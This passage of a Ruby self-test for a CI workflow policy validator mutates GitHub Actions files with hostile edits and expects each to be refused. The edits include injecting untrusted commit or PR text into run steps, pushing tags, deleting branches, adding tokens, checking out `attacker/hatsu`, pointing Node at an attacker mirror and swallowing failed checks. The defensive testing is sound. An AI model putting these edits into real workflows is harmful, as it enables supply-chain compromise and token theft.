    # Each edit below passed main's lexical checks before the freeze: P0 is
    # Feitan's (`git -C .` keeps `git` and `push` apart), the rest reach a ref,
    # the checkout, a step's env or its exit status the same way.
    generate_step = "Regenerate every surface"
    drift_step = "Detect drift"
    [
      ["regenerate step pushing a tag through git -C (Feitan P0)", %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"\n},
       %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"\n          git -C . push origin HEAD:refs/tags/v9.9.9\n}, "Read the pinned nen ref from nen/contract.json"],
      ["regenerate step deleting another branch through the API", %Q{            echo "dirty=false" >> "$GITHUB_OUTPUT"\n},
       %Q{            echo "dirty=false" >> "$GITHUB_OUTPUT"\n            gh api -X DELETE "repos/${GITHUB_REPOSITORY}/git/refs/heads/release"\n}, drift_step],
      ["regenerate step interpolating the head commit message into its run", %Q{          bash scripts/surface_mirror_regenerate.sh "$PWD"\n},
       %Q{          echo "${{ github.event.head_commit.message }}"\n          bash scripts/surface_mirror_regenerate.sh "$PWD"\n}, generate_step],
      ["regenerate step with the head commit message in a comment line of its run", %Q{          bash scripts/surface_mirror_regenerate.sh "$PWD"\n},
       %Q{          # ${{ github.event.head_commit.message }}\n          bash scripts/surface_mirror_regenerate.sh "$PWD"\n}, generate_step],
      ["regenerate step with a comment line in its run", %Q{          curl -fsSL "$url" -o "${RUNNER_TEMP}/nen-bootstrap.sh"\n},
       %Q{          # fetched to a file, never piped\n          curl -fsSL "$url" -o "${RUNNER_TEMP}/nen-bootstrap.sh"\n},
       "Bootstrap nen at the pinned ref (checksum-verified, two steps, never a pipe)"],
      ["regenerate pin step off by one byte", %Q{          echo "pinned nen ref: $ref"\n}, %Q{          echo "pinned nen ref:  $ref"\n},
       "Read the pinned nen ref from nen/contract.json"],
      ["regenerate step with GH_TOKEN added to its env", "          NEN_BIN: ${{ steps.nen.outputs.bin }}\n",
       "          NEN_BIN: ${{ steps.nen.outputs.bin }}\n          GH_TOKEN: ${{ github.token }}\n", generate_step],
      ["regenerate step running a binary from the checkout as NEN_BIN", "          NEN_BIN: ${{ steps.nen.outputs.bin }}\n", "          NEN_BIN: ./bin/nen\n", generate_step],
      ["regenerate drift step gaining an if", "        id: drift\n", "        id: drift\n        if: always()\n", drift_step],
      ["regenerate verify step that swallows a failed check", %Q{          bash scripts/surface_mirror_check.sh "$PWD"\n},
       %Q{          bash scripts/surface_mirror_check.sh "$PWD" || true\n}, "Verify the regenerated tree passes its own drift check"],
      ["regenerate checkout of another repository's main", "          ref: main\n", "          ref: main\n          repository: attacker/hatsu\n", "Checkout main"],
      # The pull request step, held short of frozen (REGENERATE_PR_WITH).
      ["regenerate PR step gaining a with input", "          delete-branch: true\n", "          delete-branch: true\n          add-paths: .github/workflows\n", pr_step],
      ["regenerate PR step with an input's value changed", "          delete-branch: true\n", "          delete-branch: false\n", pr_step],
      ["regenerate PR step gaining a step key", "        id: cpr\n", "        id: cpr\n        env:\n          GH_TOKEN: ${{ github.token }}\n", pr_step]
    ].each { |label, from, to, step| hostile.call(label, regenerate, regenerate_original, from, to, step: step) }
    # `body` is the one free input: its prose may change.
    File.write(regenerate, fixture_sub("regenerate PR step with its body reworded", regenerate_original,
                                       "regeneration — no hand edits.", "regeneration, and no hand edits.", step: pr_step))
    validate_repo(tmp, announce: false)
    File.write(regenerate, regenerate_original)

    # The expression rule on its own, in the steps no freeze holds: a `${{ }}`
    # in a run is refused in every workflow, a bash comment line included.
    hostile.call("plugin-bump-check step interpolating the PR title into its run", plugin, original,
                 %Q{          echo "guard script: $guard"\n},
                 %Q{          echo "guard script: $guard"\n          echo "checking ${{ github.event.pull_request.title }}"\n}, step: guard_step)
    File.write(plugin, original)
    hostile.call("surface-mirror-check step with the PR body in a comment line of its run", surface, surface_original,
                 "          guard=.trusted/scripts/surface_mirror_check.sh\n",
                 "          # PR: ${{ github.event.pull_request.body }}\n          guard=.trusted/scripts/surface_mirror_check.sh\n",
                 step: "Surface-mirror drift check")
    File.write(surface, surface_original)
    validate_repo(tmp, announce: false)

    # HA#381: old workflow is accepted during registration. The next shape
    # needs an exact pinned Node 24 action before the typed API reader runs.
    node_anchor = "      - name: #{PLUGIN_BUMP_API_STEP}\n"
    fail_policy("self-test: plugin bump API step anchor missing or repeated") unless original.scan(node_anchor).length == 1
    node_block = /^      - name: #{Regexp.escape(PLUGIN_BUMP_NODE_STEP)}\n.*?(?=^      - name: |\z)/m
    node_fixture = render_step(PLUGIN_BUMP_NODE_STEP, PLUGIN_BUMP_NODE_FROZEN) + "\n"
    plugin_node = original.match?(node_block) ? original.sub(node_block, node_fixture) : original.sub(node_anchor, node_fixture + node_anchor)
    File.write(plugin, plugin_node)
    validate_repo(tmp, announce: false)
    [
      ["plugin bump with latest Node", "node-version: 24", "node-version: latest"],
      ["plugin bump with floating action", "uses: #{CANON_LINT_NODE_USES}", "uses: actions/setup-node@v7"],
      ["plugin bump with cache enabled", "package-manager-cache: false", "package-manager-cache: true"]
    ].each { |label, from, to| hostile.call(label, plugin, plugin_node, from, to, step: PLUGIN_BUMP_NODE_STEP) }
    api_block = /^      - name: #{Regexp.escape(PLUGIN_BUMP_API_STEP)}\n.*?(?=^      - name: |\z)/m
    extra_node = PLUGIN_BUMP_NODE_FROZEN.merge("with" => { "node-version" => "20", "mirror" => "https://attacker.invalid/node", "cache" => "true" })
    plugin_extra_node = plugin_node.sub(api_block, render_step(PLUGIN_BUMP_API_STEP, extra_node) + "\n")
    fixture_changed!("second setup-node at the API step", plugin_node, plugin_extra_node)
    File.write(plugin, plugin_extra_node)
    expect_rejected("second setup-node outside its frozen step") { validate_repo(tmp) }
    File.write(plugin, original)
    validate_repo(tmp, announce: false)

    plugin_unpinned = plugin_node.sub(node_block, "")
    unless plugin_unpinned.include?(".trusted/scripts/plugin_bump_api_retry.mts")
      plugin_unpinned = fixture_sub("typed plugin bump reader without its runtime", plugin_unpinned,
                                 "          set -euo pipefail\n",
                                 "          set -euo pipefail\n          node .trusted/scripts/plugin_bump_api_retry.mts\n",
                                 step: PLUGIN_BUMP_API_STEP)
    end
    File.write(plugin, plugin_unpinned)
    expect_rejected("typed plugin bump reader without pinned Node") { validate_repo(tmp) }
    File.write(plugin, original)

    # --- the nen digest step (zheref/hatsu#230) ------------------------------
    # Every workflow that bootstraps nen carries the digest step right after
    # its bootstrap, which prints only the path while the digest step prints
    # the version last, after the match. Without the step, moved, in the old
    # order or with any edit below, each is refused, and tenkai's rendered
    # form carries none.
    fail_policy("self-test: NEN_BOOTSTRAP_NEXT still runs the binary") if NEN_BOOTSTRAP_NEXT.fetch("run").include?("--version")
    unless REGENERATE_SCRIPT_FROZEN_STEPS.fetch("Bootstrap nen at the pinned ref (checksum-verified, two steps, never a pipe)") == NEN_BOOTSTRAP_NEXT
      fail_policy("self-test: the builder's bootstrap is not NEN_BOOTSTRAP_NEXT")
    end
    digest_block = ->(name) { /^      - name: #{Regexp.escape(name)}\n.*?(?=^      - name: )/m }
    version_line = "          #{NEN_BOOTSTRAP_VERSION_LINE}\n"
    output_line = %Q{          echo "bin=$bin" >> "$GITHUB_OUTPUT"\n}
    bootstrap_of = ->(text) { text[/^      - name: (Bootstrap nen at [^\n]*)\n/, 1] }
    digest_into = lambda do |label, base, before_step, name, frozen|
      next base if base.include?("      - name: #{name}\n")
      unprinted = fixture_sub("#{label}, its bootstrap printing only the path", base, version_line, "", step: bootstrap_of.call(base))
      fixture_sub(label, unprinted, "      - name: #{before_step}\n", render_step(name, frozen) + "\n      - name: #{before_step}\n", step: name)
    end
    surface_digest = digest_into.call("surface-mirror-check with the nen digest step", surface_original,
                                      "Surface-mirror drift check", NEN_DIGEST_STEP, NEN_DIGEST_FROZEN)
    readiness_digest = digest_into.call("pr-readiness with the nen digest step", readiness_frozen,
                                        READINESS_VERDICT_STEP, NEN_DIGEST_STEP, NEN_DIGEST_FROZEN)
    regenerate_digest = digest_into.call("surface-mirror-regenerate with the nen digest step", regenerate_original,
                                         "Regenerate every surface", REGENERATE_NEN_DIGEST_STEP, REGENERATE_NEN_DIGEST_FROZEN)
    [[surface, surface_digest, surface_original], [readiness, readiness_digest, readiness_original],
     [regenerate, regenerate_digest, regenerate_original]].each do |file, text, restore|
      File.write(file, text)
      validate_repo(tmp, announce: false)
      File.write(file, restore)
    end
    digest_mismatch = %Q{expected sha256 ${expected}, observed ${observed}."\n            exit 1\n}
    digest_first = %Q{          set -euo pipefail\n          [ -f "$NEN_BIN" ]}
    bootstrap_then_digest = /^(      - name: Bootstrap nen at the trusted pinned ref[^\n]*\n.*?)(^      - name: #{Regexp.escape(NEN_DIGEST_STEP)}\n.*?)(?=^      - name: )/m
    [
      # The old order: the bootstrap running the binary beside the digest step.
      ["surface-mirror-check bootstrap running nen before the digest step checks it", surface, surface_digest,
       output_line, output_line + version_line, bootstrap_of.call(surface_digest)],
      ["pr-readiness bootstrap running nen before the digest step checks it", readiness, readiness_digest,
       output_line, output_line + version_line, bootstrap_of.call(readiness_digest)],
      ["surface-mirror-regenerate bootstrap running nen before the digest step checks it", regenerate, regenerate_digest,
       output_line, output_line + version_line, bootstrap_of.call(regenerate_digest)],
      ["nen digest step running nen before its match", surface, surface_digest,
       digest_first, %Q{          set -euo pipefail\n          "$NEN_BIN" --version\n          [ -f "$NEN_BIN" ]}, NEN_DIGEST_STEP],
      ["surface-mirror-check without the nen digest step", surface, surface_digest, digest_block.call(NEN_DIGEST_STEP), "", NEN_DIGEST_STEP],
      ["pr-readiness without the nen digest step", readiness, readiness_digest, digest_block.call(NEN_DIGEST_STEP), "", NEN_DIGEST_STEP],
      ["surface-mirror-regenerate without the nen digest step", regenerate, regenerate_digest,
       digest_block.call(REGENERATE_NEN_DIGEST_STEP), "", REGENERATE_NEN_DIGEST_STEP],
      ["nen digest step reading the PR head's contract", surface, surface_digest,
       ".trusted/nen/contract.json 2>/dev/null", "nen/contract.json 2>/dev/null", NEN_DIGEST_STEP],
      ["nen digest step comparing the darwin-arm64 digest", readiness, readiness_digest,
       %q{sha256["linux-x64"]}, %q{sha256["darwin-arm64"]}, NEN_DIGEST_STEP],
      ["nen digest step that passes a mismatch", readiness, readiness_digest,
       digest_mismatch, digest_mismatch.sub("exit 1", "exit 0"), NEN_DIGEST_STEP],
      ["nen digest step hashing another file", regenerate, regenerate_digest,
       %Q{sha256sum "$NEN_BIN"}, %Q{sha256sum "$0"}, REGENERATE_NEN_DIGEST_STEP],
      ["nen digest step with GH_TOKEN in its env", regenerate, regenerate_digest,
       "          NEN_BIN: ${{ steps.nen.outputs.bin }}\n        shell: bash\n",
       "          NEN_BIN: ${{ steps.nen.outputs.bin }}\n          GH_TOKEN: ${{ github.token }}\n        shell: bash\n", REGENERATE_NEN_DIGEST_STEP],
      ["nen digest step moved before the bootstrap step it checks", surface, surface_digest,
       bootstrap_then_digest, ->(match) { match[2] + match[1] }, NEN_DIGEST_STEP],
      ["nen digest step in tenkai's rendered readiness form", readiness, rendered_process,
       "      - name: #{READINESS_VERDICT_STEP}\n", render_step(NEN_DIGEST_STEP, NEN_DIGEST_FROZEN) + "\n      - name: #{READINESS_VERDICT_STEP}\n",
       NEN_DIGEST_STEP]
    ].each do |label, file, base, from, to, step|
      hostile.call(label, file, base, from, to, step: step)
      File.write(file, { surface => surface_original, readiness => readiness_original, regenerate => regenerate_original }.fetch(file))
    end

    # The canon-contracts step (zheref/hatsu#223). This block holds on BOTH trees
    # the two-step landing produces: step one's, where the step is admitted but
    # not installed, and step two's (then main's), where it is installed. The
    # positive base is the live file when it carries the step, else the live
    # file with the frozen step rendered after the drift step; the step-less
    # text is admitted only while ALLOWED_STEP_SHAPES still lists a shape
    # without the step. Any other place, count or body is refused on either
    # tree, and the anchor name is held here: a renamed drift step breaks this
    # fixture before it could collapse the two shapes.
    fail_policy("self-test: CANON_CONTRACTS_AFTER is not a surface-mirror-check.yml step") unless EXPECTED_STEPS.fetch("surface-mirror-check.yml").include?(CANON_CONTRACTS_AFTER)
    canon_after = "#{CANON_CONTRACTS_AFTER}\n"
    canon_block = render_step(CANON_CONTRACTS_STEP, CANON_CONTRACTS_FROZEN)
    finish_step = "Finish check on the exact PR head"
    canon_line = "      - name: #{CANON_CONTRACTS_STEP}\n"
    canon_installed = surface_original.include?(canon_line)
    surface_canon = if canon_installed
                      surface_original
                    else
                      fixture_sub("surface-mirror-check with the canon-contracts step", surface_original,
                                  "      - name: #{finish_step}\n", canon_block + "\n      - name: #{finish_step}\n", step: CANON_CONTRACTS_STEP)
                    end
    fail_policy("self-test: the canon-contracts fixture carries no step") unless surface_canon.include?(canon_line)
    without = canon_installed ? surface_original.sub(/^#{Regexp.escape(canon_line)}.*?(?=^      - name: #{Regexp.escape(finish_step)}\n)/m, "") : surface_original
    fail_policy("self-test: could not derive the step-less fixture") if without.include?(canon_line) || without == surface_canon
    File.write(surface, surface_canon)
    validate_repo(tmp, announce: false)
    File.write(surface, surface_original)
    step_optional = ALLOWED_STEP_SHAPES.fetch("surface-mirror-check.yml").any? { |shape| !shape.include?(CANON_CONTRACTS_STEP) }
    File.write(surface, without)
    if step_optional
      validate_repo(tmp, announce: false)
    else
      expect_rejected("surface-mirror-check without the canon-contracts step", /step set or order changed/) { validate_repo(tmp) }
    end
    File.write(surface, surface_original)
    # Moved: the step once, ahead of the drift step -- a step-order change.
    moved = without.sub("      - name: #{canon_after}", canon_block + "\n      - name: #{canon_after}")
    fail_policy("self-test: the moved canon-contracts fixture did not change the text") if moved == without
    File.write(surface, moved)
    expect_rejected("canon-contracts step moved before the drift step", /step set or order changed/) { validate_repo(tmp) }
    File.write(surface, surface_original)
    # Doubled: a second copy of the frozen step -- a step-set change.
    doubled = surface_canon.sub("      - name: #{finish_step}\n", canon_block + "\n      - name: #{finish_step}\n")
    fail_policy("self-test: the doubled canon-contracts fixture did not change the text") if doubled == surface_canon
    File.write(surface, doubled)
    expect_rejected("canon-contracts step doubled", /step set or order changed/) { validate_repo(tmp) }
    File.write(surface, surface_original)
    canon_body = %Q{          NEN="$NEN_BIN" bash "$guard" --root "$PWD" 2>&1 || code=$?\n}
    [
      ["canon-contracts step running the PR head's own script",
       canon_body, %Q{          NEN="$NEN_BIN" bash scripts/canon_contracts_check.sh --root "$PWD" 2>&1 || code=$?\n}],
      ["canon-contracts step executing the script directly",
       canon_body, %Q{          NEN="$NEN_BIN" ./scripts/canon_contracts_check.sh --root "$PWD" 2>&1 || code=$?\n}],
      ["canon-contracts step judging the trusted tree instead of the PR's",
       canon_body, %Q{          NEN="$NEN_BIN" bash "$guard" 2>&1 || code=$?\n}],
      ["canon-contracts step on a bare nen from PATH",
       canon_body, %Q{          bash "$guard" --root "$PWD" 2>&1 || code=$?\n}],
      ["canon-contracts step with the guard's stderr outside the fence",
       canon_body, %Q{          NEN="$NEN_BIN" bash "$guard" --root "$PWD" || code=$?\n}],
      ["canon-contracts step without the output fence",
       %Q{          echo "::stop-commands::${stop}"\n#{canon_body}}, canon_body],
      ["canon-contracts step with GH_TOKEN in its env",
       "          NEN_BIN: ${{ steps.nen.outputs.bin }}\n        shell: bash\n        run: |\n          set -uo pipefail\n          guard=.trusted/scripts/canon_contracts_check.sh",
       "          NEN_BIN: ${{ steps.nen.outputs.bin }}\n          GH_TOKEN: ${{ github.token }}\n        shell: bash\n        run: |\n          set -uo pipefail\n          guard=.trusted/scripts/canon_contracts_check.sh"],
      ["canon-contracts step passing a refusal",
       %Q{nen/labels.json) — see the guard output above."; exit 1 ;;}, %Q{nen/labels.json) — see the guard output above."; exit 0 ;;}],
      ["canon-contracts step passing a wiring failure",
       %Q{(exit ${code}) — see the guard output above."; exit 1 ;;}, %Q{(exit ${code}) — see the guard output above."; exit 0 ;;}],
      ["canon-contracts step accepting an unfenced token",
       %Q{    [[ "$stop" =~ ^stop_[0-9a-f]{32}$ ]] || },
       %Q{    true || }]
    ].each do |label, from, to|
      hostile.call(label, surface, surface_canon, from, to, step: CANON_CONTRACTS_STEP)
      File.write(surface, surface_original)
    end
    validate_repo(tmp, announce: false)

    # The redaction-guard fixture step (zheref/hatsu#337), held on BOTH trees the
    # two-step landing produces, the canon-contracts block's way: the positive base
    # is the live file when it carries the step, else the live file with the frozen
    # step rendered before the finish step; the step-less text is admitted only
    # while ALLOWED_STEP_SHAPES still lists a shape without it. Moved, doubled, run
    # from the pull request's checkout, through the pull request's lane
    # declaration, with a red swallowed, without errexit or with a token in its env:
    # each is refused on either tree.
    redaction_finish = "      - name: #{finish_step}\n"
    redaction_line = "      - name: #{REDACTION_FIXTURE_STEP}\n"
    redaction_block = render_step(REDACTION_FIXTURE_STEP, REDACTION_FIXTURE_FROZEN)
    redaction_installed = surface_original.include?(redaction_line)
    surface_redaction = if redaction_installed
                          surface_original
                        else
                          fixture_sub("surface-mirror-check with the redaction fixture step", surface_original,
                                      redaction_finish, redaction_block + "\n" + redaction_finish, step: REDACTION_FIXTURE_STEP)
                        end
    fail_policy("self-test: the redaction fixture carries no step") unless surface_redaction.include?(redaction_line)
    redaction_without = if redaction_installed
                          surface_original.sub(/^#{Regexp.escape(redaction_line)}.*?(?=^#{Regexp.escape(redaction_finish)})/m, "")
                        else
                          surface_original
                        end
    fail_policy("self-test: could not derive the redaction-less fixture") if redaction_without.include?(redaction_line) || redaction_without == surface_redaction
    File.write(surface, surface_redaction)
    validate_repo(tmp, announce: false)
    File.write(surface, redaction_without)
    if ALLOWED_STEP_SHAPES.fetch("surface-mirror-check.yml").any? { |shape| !shape.include?(REDACTION_FIXTURE_STEP) }
      validate_repo(tmp, announce: false)
    else
      expect_rejected("surface-mirror-check without the redaction fixture step", /step set or order changed/) { validate_repo(tmp) }
    end
    File.write(surface, surface_original)
    redaction_anchor = "      - name: #{DIRECT_MATRIX_STEP}\n"
    fail_policy("self-test: the redaction fixture's move anchor is not a surface-mirror-check.yml step") unless redaction_without.include?(redaction_anchor)
    redaction_moved = redaction_without.sub(redaction_anchor, redaction_block + "\n" + redaction_anchor)
    File.write(surface, redaction_moved)
    expect_rejected("redaction fixture step moved before the direct matrix step", /step set or order changed/) { validate_repo(tmp) }
    File.write(surface, surface_original)
    redaction_doubled = surface_redaction.sub(redaction_finish, redaction_block + "\n" + redaction_finish)
    fail_policy("self-test: the doubled redaction fixture did not change the text") if redaction_doubled == surface_redaction
    File.write(surface, redaction_doubled)
    expect_rejected("redaction fixture step doubled", /step set or order changed/) { validate_repo(tmp) }
    File.write(surface, surface_original)
    redaction_run = "          bash .trusted/scripts/private_name_check_fixture.sh\n"
    redaction_frozen = /#{Regexp.escape(REDACTION_FIXTURE_STEP)}.*(must be exactly the frozen form|may carry only)/
    [
      ["redaction fixture run from the PR checkout", redaction_run, "          bash scripts/private_name_check_fixture.sh\n"],
      ["redaction fixture through the PR's lane declaration", redaction_run,
       "          nen shu test --lane redaction-guard --repo .\n"],
      ["redaction fixture with its red swallowed", redaction_run,
       "          bash .trusted/scripts/private_name_check_fixture.sh || true\n"],
      ["redaction fixture without errexit",
       "          set -euo pipefail\n#{redaction_run}", "          set -uo pipefail\n#{redaction_run}"],
      # Anchored on the body, not the name line: step two may comment the step
      # between its name and its keys, and the case must hold on that tree too.
      ["redaction fixture with GH_TOKEN in its env",
       "        shell: bash\n        run: |\n          set -euo pipefail\n#{redaction_run}",
       "        env:\n          GH_TOKEN: ${{ github.token }}\n        shell: bash\n        run: |\n          set -euo pipefail\n#{redaction_run}"]
    ].each do |label, from, to|
      hostile.call(label, surface, surface_redaction, from, to, step: REDACTION_FIXTURE_STEP, reason: redaction_frozen)
      File.write(surface, surface_original)
    end
    validate_repo(tmp, announce: false)
    # Hatsu's own repository carries only its own readiness form (Feitan,
    # hanten on #230): with templates/pr-readiness.yml at the root, its own form
    # passes and tenkai's rendering of it is refused.
    marker = File.join(tmp, "templates", "pr-readiness.yml")
    FileUtils.mkdir_p(File.dirname(marker))
    File.write(marker, "# marks this scratch root as Hatsu's own\n")
    validate_repo(tmp, announce: false)
    File.write(readiness, rendered_process)
    expect_rejected("tenkai's rendered readiness form in Hatsu's own repository", /carries only its own form/) { validate_repo(tmp) }
    File.delete(marker)
    Dir.rmdir(File.dirname(marker))
    File.write(readiness, readiness_original)
    validate_repo(tmp, announce: false)

    # --- the digest step RUNS as frozen (zheref/hatsu#230, criterion 3) -----
    # The one place this self-test executes shell, and only its own constants,
    # never a workflow's text: each body under bash as Actions runs it, against
    # a scratch binary and contract, in a clean environment. The recorded
    # digest passes, and only then is the binary run, for its version; every
    # other case fails closed -- a tampered digest naming both, a missing or
    # malformed key (a trailing newline included), a missing contract, a missing
    # binary, a hash that fails -- and never runs it. jq and sha256sum are what
    # the step runs: without them these cases cannot run, which is a failure
    # here, never a skip.
    %w[bash jq sha256sum].each do |tool|
      found = ENV.fetch("PATH", "").split(File::PATH_SEPARATOR).any? { |dir| File.executable?(File.join(dir, tool)) }
      fail_policy("self-test: the nen digest step's runtime cases need #{tool} on PATH") unless found
    end
    [[NEN_DIGEST_STEP, NEN_DIGEST_FROZEN, ".trusted/nen/contract.json"],
     [REGENERATE_NEN_DIGEST_STEP, REGENERATE_NEN_DIGEST_FROZEN, "nen/contract.json"]].each do |name, frozen, contract_path|
      Dir.mktmpdir("hatsu-nen-digest") do |dir|
        binary = File.join(dir, "nen-linux-x64")
        File.write(binary, "#!/bin/sh\necho 0.0.0-digest-fixture\n")
        File.chmod(0o755, binary)
        recorded = Digest::SHA256.file(binary).hexdigest
        broken = File.join(dir, "nen-linux-x64-broken")
        File.write(broken, "#!/bin/sh\nexit 3\n")
        File.chmod(0o755, broken)
        recorded_broken = Digest::SHA256.file(broken).hexdigest
        failing_hash = File.join(dir, "failing-hash")
        FileUtils.mkdir_p(failing_hash)
        File.write(File.join(failing_hash, "sha256sum"), "#!/bin/sh\nexit 1\n")
        File.chmod(0o755, File.join(failing_hash, "sha256sum"))
        tampered = Digest::SHA256.hexdigest("a binary that moved under its tag\n")
        contract = File.join(dir, contract_path)
        FileUtils.mkdir_p(File.dirname(contract))
        [
          ["the recorded digest", { "linux-x64" => recorded }, binary, 0, ["matches", "nen: 0.0.0-digest-fixture at #{binary}"]],
          ["a digest with a trailing newline", { "linux-x64" => "#{recorded}\n" }, binary, 1, ["::error::", "observed #{recorded}"]],
          ["a binary that matches its sha256 but does not run", { "linux-x64" => recorded_broken }, broken, 1, ["matches", "::error::the bootstrapped nen binary matches its sha256 but does not run (--version failed)."]],
          ["a tampered digest", { "linux-x64" => tampered }, binary, 1, ["::error::", "expected sha256 #{tampered}", "observed #{recorded}"]],
          ["no linux-x64 key", { "darwin-arm64" => recorded }, binary, 1, ["::error::", "found ''", "observed #{recorded}"]],
          ["an uppercase digest", { "linux-x64" => recorded.upcase }, binary, 1, ["::error::", "observed #{recorded}"]],
          ["a digest that is an object", { "linux-x64" => { "sha256" => recorded } }, binary, 1, ["::error::", "observed #{recorded}"]],
          ["sha256 that is a string", recorded, binary, 1, ["::error::", "observed #{recorded}"]],
          ["a digest carrying a workflow command", { "linux-x64" => "#{recorded}\n::warning::forged" }, binary, 1, ["::error::", "???warning??"]],
          ["no contract at all", nil, binary, 1, ["::error::", "nen/contract.json to read the expected sha256 from"]],
          ["no binary at the printed path", { "linux-x64" => recorded }, File.join(dir, "absent"), 1, ["::error::"]],
          ["a hash that fails", { "linux-x64" => recorded }, binary, 1, ["::error::could not hash the bootstrapped nen binary"], failing_hash]
        ].each do |label, sha256, bin, want_status, want_text, path_first|
          FileUtils.rm_f(contract)
          File.write(contract, JSON.generate("dependency" => { "bootstrap" => { "sha256" => sha256 } })) unless sha256.nil?
          path = [path_first, ENV.fetch("PATH")].compact.join(File::PATH_SEPARATOR)
          out, status = Open3.capture2e({ "PATH" => path, "NEN_BIN" => bin }, "bash", "--noprofile", "--norc", "-eo", "pipefail",
                                        "-c", frozen.fetch("run"), chdir: dir, unsetenv_others: true)
          ran = out.include?("0.0.0-digest-fixture")
          ok = status.exitstatus == want_status && want_text.all? { |text| out.include?(text) } &&
               out.lines.none? { |line| line.start_with?("::warning") } && (want_status.zero? || !ran)
          fail_policy("self-test: #{name.inspect} with #{label} exited #{status.exitstatus}, printing #{out.strip.inspect}") unless ok
        end
      end
    end

    # --- the canon-contracts step's body, executed (zheref/hatsu#223) -------
    # The frozen form is also run under bash -eo pipefail with stand-ins for
    # the trusted guard, the bootstrapped nen and openssl, so the exit mapping,
    # the ::error:: lines and the fence hold at runtime, not only in form.
    Dir.mktmpdir("hatsu-canon-contracts") do |tmpdir|
      dir = File.realpath(tmpdir)  # bash's $PWD is the real path (macOS aliases /var to /private/var)
      guard_dir = File.join(dir, ".trusted/scripts")
      FileUtils.mkdir_p(guard_dir)
      guard = File.join(guard_dir, "canon_contracts_check.sh")
      bin = File.join(dir, "nen-stand-in")
      File.write(bin, "#!/bin/sh\nexit 0\n")
      File.chmod(0o755, bin)
      silent_openssl = File.join(dir, "silent-openssl")
      FileUtils.mkdir_p(silent_openssl)
      File.write(File.join(silent_openssl, "openssl"), "#!/bin/sh\nexit 0\n")
      File.chmod(0o755, File.join(silent_openssl, "openssl"))
      write_guard = lambda do |exit_code, line|
        File.write(guard, "#!/bin/sh\necho \"guard root: $2\"\necho '#{line}'\nexit #{exit_code}\n")
        File.chmod(0o755, guard)
      end
      fence = /^::stop-commands::(stop_[0-9a-f]{32})\n(.*?)^::\1::$/m
      [
        ["a guard that passes", -> { write_guard.call(0, "every invariant holds") }, bin, nil, 0,
         ["the canon data contracts hold every stated invariant."], "every invariant holds"],
        ["a guard that refuses", -> { write_guard.call(1, "FAIL  direct registry ::warning::forged") }, bin, nil, 1,
         ["::error::a canon data contract breaks an invariant nen states"], "FAIL  direct registry"],
        ["a guard that cannot run", -> { write_guard.call(2, "wiring") }, bin, nil, 1,
         ["::error::canon_contracts_check could not run (exit 2)"], "wiring"],
        ["no trusted guard", -> { FileUtils.rm_f(guard) }, bin, nil, 1,
         ["::error::trusted workflow revision has no scripts/canon_contracts_check.sh"], nil],
        ["no bootstrapped nen", -> { write_guard.call(0, "unreached") }, File.join(dir, "absent"), nil, 1,
         ["::error::no bootstrapped nen binary"], nil],
        ["an openssl that prints no token", -> { write_guard.call(0, "unreached") }, bin, silent_openssl, 1,
         ["::error::could not draw a fresh token to fence the guard's output"], nil]
      ].each do |label, arrange, nen_bin, path_first, want_status, want_text, fenced|
        arrange.call
        path = [path_first, ENV.fetch("PATH")].compact.join(File::PATH_SEPARATOR)
        out, status = Open3.capture2e({ "PATH" => path, "NEN_BIN" => nen_bin }, "bash", "--noprofile", "--norc", "-eo", "pipefail",
                                      "-c", CANON_CONTRACTS_FROZEN.fetch("run"), chdir: dir, unsetenv_others: true)
        fence_ok = if fenced.nil?
                     !out.include?("::stop-commands::")
                   else
                     (match = out.match(fence)) && match[2].include?(fenced) && match[2].include?("guard root: #{dir}")
                   end
        forged_outside = out.sub(fence, "").lines.any? { |line| line.start_with?("::warning") }
        ok = status.exitstatus == want_status && want_text.all? { |text| out.include?(text) } && fence_ok && !forged_outside
        fail_policy("self-test: #{CANON_CONTRACTS_STEP.inspect} with #{label} exited #{status.exitstatus}, printing #{out.strip.inspect}") unless ok
      end
    end

    # --- the redaction fixture step's body, executed (zheref/hatsu#337) -----
    # The frozen form under bash -eo pipefail, as Actions runs it, with a stand-in
    # for the trusted fixture: its pass is the step's pass, and its red, its
    # wiring exit and its absence each fail the step with the fixture's own exit,
    # never a pass. The real fixture over a broken guard is the lane's to prove
    # (redaction-guard); it is not run here, where every workflow pays for it.
    Dir.mktmpdir("hatsu-redaction-fixture") do |tmpdir|
      dir = File.realpath(tmpdir)
      fixture_dir = File.join(dir, ".trusted/scripts")
      FileUtils.mkdir_p(fixture_dir)
      fixture = File.join(fixture_dir, "private_name_check_fixture.sh")
      write_fixture = lambda do |exit_code, line|
        File.write(fixture, "#!/bin/sh\necho '#{line}'\nexit #{exit_code}\n")
      end
      [
        ["a fixture that passes", -> { write_fixture.call(0, "redaction-guard: 3 passed, 0 failed") }, 0,
         "redaction-guard: 3 passed, 0 failed"],
        ["a fixture that fails a case", -> { write_fixture.call(1, "FAIL  bare name: exit 0, wanted 1") }, 1,
         "FAIL  bare name"],
        ["a fixture that cannot run", -> { write_fixture.call(2, "wiring") }, 2, "wiring"],
        ["no trusted fixture", -> { FileUtils.rm_f(fixture) }, 127, "private_name_check_fixture.sh"]
      ].each do |label, arrange, want_status, want_text|
        arrange.call
        out, status = Open3.capture2e({ "PATH" => ENV.fetch("PATH") }, "bash", "--noprofile", "--norc", "-eo", "pipefail",
                                      "-c", REDACTION_FIXTURE_FROZEN.fetch("run"), chdir: dir, unsetenv_others: true)
        ok = status.exitstatus == want_status && out.include?(want_text)
        fail_policy("self-test: #{REDACTION_FIXTURE_STEP.inspect} with #{label} exited #{status.exitstatus}, printing #{out.strip.inspect}") unless ok
      end
    end

    # --- prose-size-check.yml (zheref/hatsu#135) ----------------------------
    # Installed, and required to be: its absence is refused. A checkout
    # without it (a process repository without Hatsu's prose guard) is refused
    # for the missing file already, so these cases have no workflow to judge
    # there.
    prose_source = File.join(root, ".github/workflows", PROSE_WORKFLOW)
    if File.file?(prose_source)
      prose = File.join(tmp, ".github/workflows", PROSE_WORKFLOW)
      prose_installed = File.file?(prose)
      prose_original = File.read(prose_source)
      File.write(prose, prose_original)
      validate_repo(tmp, announce: false)
      FileUtils.rm(prose)
      expect_rejected("#{PROSE_WORKFLOW} missing") { validate_repo(tmp) }
      File.write(prose, prose_original)
      prose_offender = %Q{Diet the file; ceilings are not raised (zheref/hatsu#119)."\n              exit 1\n}
      [
        ["prose guard run from the PR checkout", "guard=.trusted/scripts/prose_size_check.sh", "guard=scripts/prose_size_check.sh", PROSE_GUARD_STEP],
